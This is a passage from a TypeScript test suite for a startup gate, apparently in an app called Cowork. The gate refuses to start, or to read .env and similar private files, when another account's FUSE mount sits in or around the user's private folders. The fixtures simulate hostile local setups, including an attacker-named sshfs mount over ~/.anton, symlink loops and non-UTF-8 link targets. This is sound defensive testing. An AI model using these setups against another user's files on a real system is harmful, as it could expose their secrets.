  it('drops an administrator’s FUSE mount before the walk, and walks beside another account’s, where a link whose text is no valid UTF-8 refuses the start', () => {
    linuxAccounts({ admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
    folder(home, 0o700);
    folder(anton, 0o700);
    const accounts = path.join(home, 'accounts');
    fs.symlinkSync(Buffer.concat([Buffer.from(path.join(root, 'b') + path.sep), Buffer.from([0xff])]), accounts);
    const top = desktopMountElsewhere(4242);

    control.mountInfo = fuseLine(top, process.getuid!() + 2);
    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.readlinks).toEqual([]);
    expect(control.readdirs).toEqual([]);

    control.mountInfo = fuseLine(top, process.getuid!() + 3);
    const refused = othersFuseStartRefusal(gateFolders(), LINUX);
    expect(refused?.refusal).toEqual({ kind: 'folder-unresolved', folder: accounts });
    expect((refused?.cause as NodeJS.ErrnoException).code).toBe('EILSEQ');
  });

  /* It tells an administrator's mount from another account's by the account
   * directory, which it reads only where the table lists a FUSE mount that
   * neither the user nor root made. */
  it('reads the account directory only where the table lists a FUSE mount that neither the user nor root made', () => {
    linuxAccounts({ admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
    folder(home, 0o700);
    folder(anton, 0o700);
    const top = desktopMountElsewhere(4242);
    const getent = () => execFileSync.mock.calls.filter(([cmd]) => String(cmd).endsWith('/getent'));

    control.mountInfo = fuseLine(top, 0) + fuseLine(desktopMountElsewhere(4243), process.getuid!()).replace(/^36 25/, '37 25');
    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(getent()).toEqual([]);

    control.mountInfo = fuseLine(top, process.getuid!() + 2);
    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(getent()).not.toEqual([]);
  });

  /* The sidecar's start asks the table again for a home it reaches through
   * such a link (`startRefusalOfHome`), and a reader whose file's own name
   * is such a link, on a filesystem that records no owner, where it takes a
   * link at that name as the user's, meets it when it follows that name. */
  it('refuses the sidecar’s start from a home, and reads no file, behind a link whose text is no valid UTF-8', async () => {
    const notUtf8 = Buffer.concat([Buffer.from(path.join(root, 'b') + path.sep), Buffer.from([0xff])]);
    const linked = path.join(root, 'linked');
    fs.symlinkSync(notUtf8, linked);
    folder(home, 0o700);
    const env = path.join(home, '.env');
    fs.symlinkSync(notUtf8, env);
    control.linkOfAnotherAccount.add(env);
    control.ownershipNotRecorded = true;
    control.mountInfo = fuseLine(desktopMountElsewhere(4242), theirs());
    const opened: string[] = [];
    control.onOpenSync = (entry, phase) => {
      if (phase === 'before') opened.push(entry);
    };

    expect(startRefusalOfHome(path.join(linked, '.cowork'), LINUX)).toMatchObject({ refusal: 'another-owner', entry: linked });
    expect(readOwnTextFileSync(env, LINUX)).toBeNull();
    expect(await readOwnFile(env, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    // Only the check of whether the home records owners opens anything (`folderRecordsOwners`).
    expect(opened).not.toContain(env);
  });

  /* The same, with a folder whose name holds that byte, which only Linux
   * lets a folder's name hold, and a root there that leads into the mount:
   * the kernel's lookup of the root by its name reaches the mount, while the
   * text Node reads of the link at `accounts` names no folder at all. */
  it.skipIf(process.platform !== 'linux')('refuses the start where a link whose text is no valid UTF-8 leads to a root that leads into another account’s FUSE mount', () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const mounted = folder(path.join(root, 'b', 'fuse'), 0o700);
    const theirFolder = Buffer.concat([Buffer.from(path.join(root, 'b') + path.sep), Buffer.from([0xff])]);
    fs.mkdirSync(theirFolder, { mode: 0o700 });
    fs.symlinkSync(mounted, Buffer.concat([theirFolder, Buffer.from(path.sep + 'a')]));
    const accounts = path.join(home, 'accounts');
    fs.symlinkSync(theirFolder, accounts);
    // The kernel's own lookup of the root by its name reaches that mount.
    expect(fs.readlinkSync(path.join(accounts, 'a'))).toBe(mounted);
    mountAt(mounted);

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'folder-unresolved', folder: accounts });
    expect((refused?.cause as NodeJS.ErrnoException).code).toBe('EILSEQ');
    expect(control.mountInfoReads).toBe(1);
    expect(readOwnTextFileSync(path.join(accounts, 'a', 'active-org.json'), LINUX)).toBeNull();
    expect(control.syncLookups).toEqual([]);
  });

  it('refuses the start for another account’s FUSE mount at the folder that holds the homes, with no link on the way', () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const top = path.dirname(home);
    mountAt(top);

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'others-fuse-mount', top, folder: home });
    expect(control.syncLookups).toEqual([]);
    expect(control.mountInfoReads).toBe(1);
    // The test's own cleanup removes that folder.
    control.syncLookupsFail = new Set();
  });

  /* Root's mount, an administrator's, who can already act as root, and the
   * user's own are no other account's. */
  it.each([
    ['the user’s own', () => process.getuid!()],
    ['root’s', () => 0],
    ['an administrator’s', () => process.getuid!() + 2],
  ])('passes a Cowork home and ~/.anton that are the tops of %s FUSE mounts', (_case, maker) => {
    linuxAccounts({ admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
    folder(home, 0o700);
    folder(anton, 0o700);
    control.mountInfo = fuseLine(home, maker()) + fuseLine(anton, maker()) + fuseLine(path.join(home, 'accounts', 'a'), maker());

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
  });

  it('refuses the start for a FUSE mount whose user_id is no number, as another account’s', () => {
    folder(home, 0o700);
    control.mountInfo = fuseLine(home, 'abc');

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top: home, folder: home });
  });

  /* The kernel writes a `user_id` for every FUSE mount, so a FUSE line that
   * names none is one the table's reading lost, and a gap in the reading
   * never reads as the user's own mount, as cowork-server takes it. */
  it('refuses the start, and reads no file, for a FUSE mount whose table line names no user_id, as another account’s', () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const env = write(path.join(anton, '.env'), 0o600, 'A=1\n');
    control.mountInfo = `36 25 0:50 / ${anton} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,group_id=0,allow_other\n`;
    control.syncLookupsFail = new Set([anton]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top: anton, folder: anton });
    expect(readOwnTextFileSync(env, LINUX)).toBeNull();
    expect(control.syncLookups).toEqual([]);
  });

  /* Another person's desktop mounts, such as `/run/user/<uid>/gvfs`, sit
   * outside every folder the gate guards. Where the walk's path and a
   * mount's part ways, the folder the walk stood in lists both names byte
   * for byte, as two entries, so the gate lists only that folder and looks
   * at nothing on the way to those mounts. It runs nothing but the account
   * directory's read, which tells an administrator's mount from theirs. */
  it('passes while another account’s FUSE mounts sit elsewhere, running nothing but the account directory’s read, listing only the folder where the ways part and looking at nothing on the way to them', () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const gvfs = desktopMountElsewhere(4242);
    control.mountInfo = fuseLine(gvfs, theirs()) + fuseLine(desktopMountElsewhere(4243), theirs()).replace(/^36 25/, '37 25');
    const parted = path.dirname(gvfs.slice(0, gvfs.indexOf(`${path.sep}run${path.sep}`)));

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(execFileSync.mock.calls.filter(([cmd]) => !String(cmd).endsWith('/getent'))).toEqual([]);
    expect([...new Set(control.readdirs)]).toEqual([parted]);
    expect(control.lstatSyncCalls.filter((entry) => entry.startsWith(`${parted}${path.sep}cowork-elsewhere-`))).toEqual([]);
  });

  /* The gate compares the walk's path with the table's one name at a time,
   * and looks at no folder on another account's way to its own mount where
   * the folder the walk stood in lists both names byte for byte. So a path
   * past PATH_MAX, after that account renamed the folders above its mount to
   * long names, or a folder of its own whose lstat fails with EIO or ESTALE,
   * takes nothing from the start, and the checks after it read and write as
   * before. Each case makes the mount's folder and returns its top. */
  const farMounts: [string, () => string][] = [
    ['a path past PATH_MAX', () => path.join(desktopMountElsewhere(4243), ...Array.from({ length: 20 }, (_, at) => String(at).padStart(250, '0')), 'mnt')],
    ['a folder whose lstat fails with EIO', () => {
      const top = desktopMountElsewhere(4242);
      control.lstatFails.set(path.dirname(top), 'EIO');
      return top;
    }],
    ['a folder below one whose lstat fails with ESTALE', () => {
      const top = desktopMountElsewhere(4242);
      control.lstatFails.set(path.dirname(path.dirname(top)), 'ESTALE');
      return top;
    }],
  ];
  it.each(farMounts)('passes, and reads and writes as before, while another account’s FUSE mount far from every folder it guards sits at %s', (_case, makeTop) => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const env = write(path.join(home, '.env'), 0o600, 'A=1\n');
    control.mountInfo = fuseLine(makeTop(), theirs());

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(refusalOfFileAt(env, LINUX)).toBeNull();
    expect(refusalOfFolderTree(home, LINUX)).toBeNull();
    expect(startRefusalOfHome(home, LINUX)).toBeNull();
    expect(readOwnTextFileSync(env, LINUX)).toBe('A=1\n');
  });

  /* A mount made after the gate ran is the second line's, which judges each
   * name by the table's path first, so a failed lstat on another account's
   * way to a mount elsewhere takes nothing from it: a file at or below the
   * mount is neither read nor written, and a pin there looks nothing up. */
  it.each(farMounts)('refuses a file, its read and a pin at the top of another account’s FUSE mount at an account root, with no lookup there, while another such mount sits at %s', (_case, makeTop) => {
    folder(home, 0o700);
    const account = folder(path.join(home, 'accounts', 'a'), 0o700);
    const file = write(path.join(account, 'state.json'), 0o600, '{}');
    control.mountInfo = fuseLine(account, theirs()) + fuseLine(makeTop(), theirs()).replace(/^36 25/, '37 25');
    control.syncLookupsFail = new Set([account]);

    expect(refusalOfFileAt(file, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: account });
    expect(readOwnTextFileSync(file, LINUX)).toBeNull();
    expect(() => pinPrivateDir(account, LINUX)).toThrow(`Another account's FUSE mount at ${account}`);
    expect(control.syncLookups).toEqual([]);
  });

  /* The walk knows the folder that holds a top by the table's path, a name
   * at a time, and needs no lstat of the folders on that path, so the
   * listing rule holds on a share that fails each lstat of them for a
   * while. */
  it('refuses the start where ~/.anton links to a name a shared folder doesn’t list beside another account’s FUSE mount, though every lstat of the table’s path to that folder fails', () => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const top = folder(path.join(shared, 'theirs'), 0o700);
    fs.symlinkSync(path.join(shared, 'theirs.'), anton);
    for (let at = shared; ; at = path.dirname(at)) {
      control.lstatFails.set(at, 'EIO');
      if (path.dirname(at) === at) break;
    }
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top, path.join(shared, 'theirs.')]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-beside', top, folder: anton, missing: path.join(shared, 'theirs.') });
    expect(refusalOfFileAt(path.join(anton, '.env'), LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(control.syncLookups).toEqual([]);
  });

  /* A walk that ends early, as at a folder another account keeps the user
   * from searching, judges the rest of the path by its names, and a top
   * below the last folder it stood in by the table's path, a name at a
   * time, where a name differs by that folder's listing or by the device
   * and inode of the entry each name finds.
   * So a mount inside the guarded folder counts though the user's path
   * spells a folder above it another way than the table does, as `share`
   * for `SHARE` on a filesystem that ignores case. The fs fake finds `share`
   * as `SHARE`. */
  it('refuses the start where the walk to ~/.anton ends at a folder the user may not search, and the table spells a folder above another account’s FUSE mount inside ~/.anton another way', () => {
    folder(home, 0o700);
    const made = folder(path.join(root, 'b', 'SHARE'), 0o777);
    const top = folder(path.join(made, 'locked', 'anton', 'sub'), 0o700);
    const share = path.join(root, 'b', 'share');
    control.respelled.set(share, made);
    fs.symlinkSync(path.join(share, 'locked', 'anton'), anton);
    // The user may not search `locked`, so the lookup of `anton` in it fails.
    control.readlinkFails.set(path.join(share, 'locked', 'anton'), 'EACCES');
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top, folder: anton });
    expect(control.syncLookups).toEqual([]);
  });

  /* Another account's FUSE mount at the root folder holds every path, and no
   * folder holds it as an entry. */
  it('refuses the start, and the checks after it refuse each file, for another account’s FUSE mount at the root folder', () => {
    folder(home, 0o700);
    control.mountInfo = fuseLine(path.sep, theirs());

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top: path.sep, folder: home });
    expect(refusalOfFileAt(path.join(home, '.env'), LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: path.sep });
    expect(control.readlinks).toEqual([]);
  });

  /* The sidecar's start reads the table itself for such a mount in the home,
   * by its path and by the home's names compared with the table's a name at
   * a time (`othersTopsUnder`), so a mount in a home whose path spells a
   * folder above it another way than the table does still refuses it. The
   * fs fake finds `share` as `SHARE`. */
  it('refuses the sidecar’s start from a home whose path spells a folder above it another way than the table does, with another account’s FUSE mount inside the home', () => {
    const made = folder(path.join(root, 'b', 'SHARE'), 0o755);
    const top = folder(path.join(made, 'home', 'accounts', 'a'), 0o700);
    control.respelled.set(path.join(root, 'b', 'share'), made);
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top]);

    expect(startRefusalOfHome(path.join(root, 'b', 'share', 'home'), LINUX)).toMatchObject({ refusal: 'another-owner-in-home', entry: top, named: { mounts: { entries: [top], count: 1 } } });
    expect(control.syncLookups).toEqual([]);
  });

  /* A folder whose name only starts as the home's does is another entry,
   * which the folder that holds both lists apart from the home and
   * `~/.anton`. */
  it('passes while another account’s FUSE mount sits beside the home, at a name that only starts as the home’s does', () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    mountAt(folder(`${home}-other`, 0o700));

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.readdirs).toContain(root);
    expect(control.syncLookups).toEqual([]);
  });

  it('passes a Cowork home and a ~/.anton that are not there, and a ~/.anton that links to nothing', () => {
    control.mountInfo = fuseLine(desktopMountElsewhere(4242), theirs());
    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();

    fs.symlinkSync(path.join(root, 'gone'), anton);
    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
  });

  it.each(['EACCES', 'EMFILE', 'ENOENT'])('refuses the start where the mount table can’t be read (%s)', (code) => {
    folder(home, 0o700);
    control.mountInfoFails = code;

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'mount-table-unread' });
    expect(refused?.message).toBe(`Cowork won't start, because it could not read the mount table (/proc/self/mountinfo) to check that no other account's FUSE mount sits at, above or inside the folders Cowork keeps private to you. Start Cowork again`);
    expect((refused?.cause as NodeJS.ErrnoException).code).toBe(code);
    expect(control.mountInfoReads).toBe(1);
  });

  /* A check after the gate that can't read the table can't tell whether
   * another account mounted its own filesystem on what it guards since the
   * gate ran, so it refuses, as the gate refuses the start, and as anton's
   * and cowork-server's checks after their gates refuse. A reader throws
   * `OwnerUnread` rather than read the file as none, so a caller that merges
   * a change into the file and writes it back writes nothing, as for a file
   * whose owner Windows can't report. Before, each check took such
   * a table as one that lists no such mount: a reader opened the file through
   * whatever answered there, and the legacy pass changed `~/.anton`'s mode.
   * Where there is no /proc at all, there is no table to read, as anton and
   * cowork-server take it too. */
  describe('each check after the gate, where its read of the mount table fails', () => {
    /* What each check meets, in this order, with every read of the table
     * failing with `code`, and the modes of the home and `~/.anton` after. */
    async function checksAfterTheGate(code: string) {
      folder(home, 0o755);
      const env = write(path.join(home, '.env'), 0o600, 'ANTON_MINDS_URL=prod');
      folder(anton, 0o755);
      const mindshub = folder(path.join(root, 'repo', '.claude-mindshub'), 0o700);
      control.mountInfoFails = code;
      const thrownBy = (run: () => unknown) => {
        try {
          run();
        } catch (err) {
          return err;
        }
        return null;
      };
      const rejectionOf = (run: () => Promise<unknown>) => run().then(() => null, (err: unknown) => err);
      const fileChecks = [refusalOfFileAt, refusalOfName].map((check) => check(env, LINUX));
      const homeChecks = [refusalOfHome, refusalOfFolderTree, startRefusalOfHome].map((check) => check(home, LINUX));
      const readers = [thrownBy(() => readOwnTextFileSync(env, LINUX)), await rejectionOf(() => readOwnFile(env, LINUX))];
      const entries = await rejectionOf(() => checkPrivateEntries(mindshub, ['config', 'tasks'], LINUX));
      const pin = thrownBy(() => pinPrivateDir(home, LINUX));
      const legacy = thrownBy(() => tightenLegacyHome(anton, LINUX));
      return { env, mindshub, fileChecks, homeChecks, readers, entries, pin, legacy, modes: [modeOf(home), modeOf(anton)] };
    }

    it.each(['EACCES', 'EMFILE'])('refuses with %s, and then reads, writes and changes nothing', async (code) => {
      const met = await checksAfterTheGate(code);
      const unread = (entry: string) => expect.objectContaining({ refusal: 'mount-table-unread', entry });

      expect(met.fileChecks).toEqual([unread(met.env), unread(met.env)]);
      expect(met.homeChecks).toEqual([unread(home), unread(home), unread(home)]);
      // A reader leaves the file unread, as where Windows can't report its owner, so each caller that keeps such a file keeps this one.
      expect(met.readers.map((err) => err instanceof OwnerUnread)).toEqual([true, true]);
      expect(met.readers).toEqual([
        expect.objectContaining({ file: met.env, cause: unread(met.env) }),
        expect.objectContaining({ file: met.env, cause: unread(met.env) }),
      ]);
      expect((met.readers[0] as Error).message).toBe((refusalOfFileAt(met.env, LINUX) as Error).message);
      expect(met.entries).toEqual(unread(met.mindshub));
      expect([met.pin, met.legacy]).toEqual([unread(home), unread(anton)]);
      expect(met.modes).toEqual([0o755, 0o755]);
      expect(refusalOfFileAt(met.env, LINUX)?.message).toBe(`Cowork could not read the mount table (/proc/self/mountinfo) to check that no other account's FUSE mount sits at, above or inside ${met.env}. Start Cowork again`);
      expect((refusalOfFileAt(met.env, LINUX)?.cause as NodeJS.ErrnoException).code).toBe(code);
    });

    it('takes a table that isn’t there (ENOENT, as with no /proc) as one that lists no such mount, so each check passes, reads and tightens', async () => {
      const met = await checksAfterTheGate('ENOENT');

      expect([...met.fileChecks, ...met.homeChecks]).toEqual([null, null, null, null, null]);
      expect([...met.readers, met.entries, met.pin, met.legacy]).toEqual([null, null, null, null, null]);
      expect(met.modes).toEqual([0o700, 0o700]);
    });
  });

  /* A folder on the way that the user may not search ends the kernel's own
   * lookup there, as it ends the gate's walk, but the account that owns that
   * folder can open it at any moment. So the rest of the path is judged by
   * its names, and such a top there, or inside the folder it names, refuses
   * the start, as a mount it made before the gate read the table. */
  it.each([
    ['above the folder it names', (locked: string) => path.join(locked, 'x', 'y'), (locked: string) => path.join(locked, 'x', 'y', 'anton')],
    ['inside the folder it names', (locked: string) => path.join(locked, 'x', 'anton', 'cowork'), (locked: string) => path.join(locked, 'x', 'anton')],
  ])('refuses the start where the walk to ~/.anton ends at a folder the user may not search, and the rest of the path names a top of another account’s FUSE mount %s', (_case, topIn, linkTo) => {
    folder(home, 0o700);
    const locked = folder(path.join(root, 'locked'), 0o700);
    folder(path.join(locked, 'x'), 0o700);
    const top = topIn(locked);
    fs.symlinkSync(linkTo(locked), anton);
    control.mountInfo = fuseLine(top, theirs());
    fs.chmodSync(locked, 0o000);
    try {
      expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top, folder: anton });
    } finally {
      fs.chmodSync(locked, 0o700);
    }
    expect(readlinksInside()).toEqual([]);
  });

  /* A loop of links passes the 40 links the kernel follows in one path, so
   * the gate refuses it, as it refuses any path past 40 links, and the
   * message names the folder. The table's line for a mount on the far side
   * of the loop names a path whose lstat fails with ELOOP too, which knows
   * that mount's folders by the table's path alone and names no other
   * folder the gate guards in its place. */
  it('refuses the start where ~/.anton is a loop of links, or leads through one', () => {
    folder(home, 0o700);
    fs.symlinkSync(path.join(root, '.anton-loop'), anton);
    fs.symlinkSync(anton, path.join(root, '.anton-loop'));
    control.mountInfo = fuseLine(desktopMountElsewhere(4242), theirs());

    const looped = othersFuseStartRefusal(gateFolders(), LINUX);
    expect(looped?.refusal).toEqual({ kind: 'folder-unresolved', folder: anton });
    expect((looped?.cause as NodeJS.ErrnoException).code).toBe('ELOOP');

    fs.rmSync(anton);
    const loop = path.join(root, 'loop');
    fs.symlinkSync(loop, loop);
    fs.symlinkSync(path.join(loop, 'x', 'anton'), anton);
    control.mountInfo = fuseLine(path.join(loop, 'x', 'anton', 'cowork'), theirs());

    const through = othersFuseStartRefusal(gateFolders(), LINUX);
    expect(through?.refusal).toEqual({ kind: 'folder-unresolved', folder: anton });
    expect((through?.cause as NodeJS.ErrnoException).code).toBe('ELOOP');
  });

  /* A name on the way that fails as every lookup of the user's fails there
   * ends the walk, as the folder the user may not search above shows for
   * EACCES: one a security module denies (EPERM), or the user's own FUSE
   * mount whose program is gone (ENOTCONN). One the next lookup may pass,
   * as on ESTALE or EIO, refuses, and the message names the folder. */
  it.each(['EPERM', 'ENOTCONN'])('ends the walk to ~/.anton at a name on the way that fails with %s, passing, and refusing for a top inside the rest of the path', (code) => {
    folder(home, 0o700);
    const stuck = folder(path.join(root, 'stuck'), 0o700);
    fs.symlinkSync(path.join(stuck, 'x', 'anton'), anton);
    control.readlinkFails.set(stuck, code);
    control.mountInfo = fuseLine(desktopMountElsewhere(4242), theirs());

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();

    const top = path.join(stuck, 'x', 'anton', 'cowork');
    control.mountInfo = fuseLine(top, theirs());

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top, folder: anton });
  });

  it.each(['ESTALE', 'EIO'])('refuses the start at a name on the way to ~/.anton that fails with %s, which the next lookup may pass', (code) => {
    folder(home, 0o700);
    const stuck = folder(path.join(root, 'stuck'), 0o700);
    fs.symlinkSync(path.join(stuck, 'x', 'anton'), anton);
    control.readlinkFails.set(stuck, code);
    control.mountInfo = fuseLine(desktopMountElsewhere(4242), theirs());

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'folder-unresolved', folder: anton });
    expect(refused?.message).toBe(`Cowork won't start, because it could not follow the path of ${anton} to check that no other account's FUSE mount sits at, above or inside it. Start Cowork again`);
    expect((refused?.cause as NodeJS.ErrnoException).code).toBe(code);
  });

  it('refuses the start where a name on the way to a folder fails to read for a reason the kernel’s own lookup would not share', () => {
    const broken = folder(path.join(root, 'broken'), 0o755);
    const behind = path.join(broken, '.cowork');
    homes = [behind];
    control.mountInfo = fuseLine(desktopMountElsewhere(4242), theirs());
    control.syncLookupsFail = new Set([broken]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'folder-unresolved', folder: behind });
  });

  it('reads nothing off Linux, where it is a no-op', () => {
    folder(home, 0o700);
    control.mountInfo = fuseLine(home, theirs());

    expect(othersFuseStartRefusal(gateFolders(), { platform: 'darwin' })).toBeNull();
    expect(othersFuseStartRefusal(gateFolders(), WINDOWS)).toBeNull();
    expect(control.mountInfoReads).toBe(0);
  });

  it('reads the mount table once, and looks nothing up, while it lists no FUSE mount another account could have made', () => {
    folder(home, 0o700);
    control.mountInfo = fuseLine(path.join(home, 'accounts', 'a'), process.getuid!()) + `2 1 8:1 / ${home} rw - ext4 /dev/test rw\n`;

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.mountInfoReads).toBe(1);
    expect(control.readlinks).toEqual([]);
  });
});

describe('pinPrivateDir', () => {
  it.each([0o022, 0o002])('creates a fresh folder at 0700 under umask %o', (mask) => {
    const previous = process.umask(mask);
    try {
      pinPrivateDir(home, LINUX);
    } finally {
      process.umask(previous);
    }
    expect(modeOf(home)).toBe(0o700);
  });

  /* A folder the pin had to close may hold what another account added while
   * it was open, so the check below runs again; one already 0700 need not. */
  it('pins an existing 0755 folder, and reports that it closed it only in the run that did', () => {
    folder(home, 0o755);
    expect(pinPrivateDir(home, LINUX)).toEqual({ ownershipRecorded: true, closedThisRun: true });
    expect(modeOf(home)).toBe(0o700);
    expect(pinPrivateDir(home, LINUX)).toEqual({ ownershipRecorded: true, closedThisRun: false });
  });

  it('pins the folder a link resolves to, and leaves the link itself', () => {
    const real = folder(path.join(root, 'real-home'), 0o755);
    fs.symlinkSync(real, home);

    pinPrivateDir(home, LINUX);

    expect(modeOf(real)).toBe(0o700);
    expect(fs.lstatSync(home).isSymbolicLink()).toBe(true);
  });

  it.each(['EPERM', 'ENOTSUP', 'EOPNOTSUPP', 'ENOSYS', 'ignore'])('uses a folder whose filesystem keeps no modes, with one warning (%s)', (behavior) => {
    folder(home, 0o755);
    control.folderChmod = behavior;
    try {
      // No mode closes such a folder, so the pin closed nothing.
      expect(pinPrivateDir(home, LINUX)).toEqual({ ownershipRecorded: true, closedThisRun: false });
      expect(pinPrivateDir(home, LINUX)).toEqual({ ownershipRecorded: true, closedThisRun: false });
    } finally {
      control.folderChmod = null;
    }
    expect(modeOf(home)).toBe(0o755);
    expect(warnings(KEEPS_NO_MODES)).toHaveLength(1);
  });

  it.each(['EIO', 'ENOSPC', 'EROFS', 'EACCES'])('refuses a folder whose chmod fails with %s, which is no filesystem without modes', (code) => {
    folder(home, 0o755);
    control.folderChmod = code;
    try {
      expect(() => pinPrivateDir(home, LINUX)).toThrow(code);
    } finally {
      control.folderChmod = null;
    }
    expect(warnings(KEEPS_NO_MODES)).toHaveLength(0);
  });

  /* Node's fchmod error names no path, so the refusal names the folder, and
   * keeps the code a caller tells a read-only filesystem by. */
  it('names the folder in a refusal whose chmod fails, and keeps its code', () => {
    folder(home, 0o755);
    control.folderChmod = 'EROFS';
    let refusal: unknown;
    try {
      pinPrivateDir(home, LINUX);
    } catch (err) {
      refusal = err;
    } finally {
      control.folderChmod = null;
    }
    expect(refusal).toMatchObject({ message: `Could not change the mode of ${home} (EROFS)`, code: 'EROFS', syscall: 'fchmod', path: home });
  });

  it('rejects a folder another account owns and leaves it unchanged', () => {
    const real = folder(path.join(root, 'someone-elses'), 0o755);
    fs.symlinkSync(real, home);
    control.ownedByAnotherAccount = new Set([real]);

    expect(() => pinPrivateDir(home, LINUX)).toThrow(/Another account/);
    expect(modeOf(real)).toBe(0o755);
    // The probe made in the folder showed this user as its owner, and is gone.
    expect(fs.readdirSync(real)).toEqual([]);
  });

  it('uses a folder on a filesystem that records no owner as it is, with one warning, once its probe shows that', () => {
    folder(home, 0o755);
    control.ownershipNotRecorded = true;

    expect(pinPrivateDir(home, LINUX)).toEqual({ ownershipRecorded: false, closedThisRun: false });
    expect(pinPrivateDir(home, LINUX)).toEqual({ ownershipRecorded: false, closedThisRun: false });

    expect(modeOf(home)).toBe(0o755);
    expect(warnings(KEEPS_NO_MODES)).toHaveLength(1);
    expect(fs.readdirSync(home)).toEqual([]);
  });

  it('refuses a project folder that is a link, naming it as one', () => {
    const elsewhere = folder(path.join(root, 'elsewhere'), 0o755);
    fs.symlinkSync(elsewhere, home);

    let refusal: unknown;
    try {
      pinPrivateDir(home, { ...LINUX, allowHomeLink: false });
    } catch (err) {
      refusal = err;
    }

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ refusal: 'link', entry: home });
    expect(modeOf(elsewhere)).toBe(0o755);
  });

  it('only creates the folder on win32, where chmod would only toggle read-only', () => {
    folder(home, 0o755);
    const fresh = path.join(root, 'fresh');

    pinPrivateDir(home, WINDOWS);
    pinPrivateDir(fresh, WINDOWS);

    expect(modeOf(home)).toBe(0o755);
    expect(fs.statSync(fresh).isDirectory()).toBe(true);
  });
});

describe('tightenHomeOnce', () => {
  beforeEach(() => {
    folder(home, 0o700);
  });

  it.runIf(process.platform === 'linux').each(['accounts', 'personal'])('refuses a same-device bind mount at %s before chmod', (name) => {
    const account = folder(path.join(home, 'accounts', 'personal'), 0o755);
    control.mountBoundary = name;
    expect(() => createPrivateAccountRoot(home, 'personal')).toThrow('another mount');
    expect(modeOf(account)).toBe(0o755);
  });

  it.runIf(process.platform === 'linux')('only falls back to the account device for missing mount metadata', () => {
    const account = folder(path.join(home, 'accounts', 'personal'), 0o755);
    control.fdInfo = { code: 'EIO' };
    expect(() => createPrivateAccountRoot(home, 'personal')).toThrow('fdinfo error');
    expect(modeOf(account)).toBe(0o755);
    control.fdInfo = { code: 'ENOENT' };
    createPrivateAccountRoot(home, 'personal');
    expect(modeOf(account)).toBe(0o700);
    fs.chmodSync(account, 0o755);
    control.fdInfo = 'pos: 0\n';
    createPrivateAccountRoot(home, 'personal');
    expect(modeOf(account)).toBe(0o700);
  });

  it.skipIf(process.platform === 'win32')('leaves the home open for a retry when invalidating its receipt fails, then repeats the walk', async () => {
    await tightenHomeOnce(home, LINUX);
    const marker = path.join(home, PRIVATE_MODES_MARKER);
    fs.copyFileSync(marker, marker + '.done');
    fs.chmodSync(home, 0o755);
    const file = write(path.join(home, 'new'), 0o644);
    control.refuseUnlink = true;
    expect(() => pinPrivateDir(home, LINUX)).toThrow('unlink denied');
    expect(modeOf(home)).toBe(0o755);
    control.refuseUnlink = false;
    pinPrivateDir(home, LINUX);
    expect(fs.existsSync(marker) || fs.existsSync(marker + '.done')).toBe(false);
    expect(await homePassIsDone(home, LINUX)).toBe(false);
    await tightenHomeOnce(home, LINUX);
    expect(modeOf(file)).toBe(0o600);
  });

  it('opens the account container without following links on boot and when selecting a root', () => {
    control.refuseContainer = true;
    expect(() => pinAccountRoots(home, LINUX)).toThrow(/refused/);
    expect(control.refusedDirectoryFlags! & fs.constants.O_NOFOLLOW).toBe(fs.constants.O_NOFOLLOW);
    control.refusedDirectoryFlags = null;
    expect(() => createPrivateAccountRoot(home, 'personal')).toThrow(/refused/);
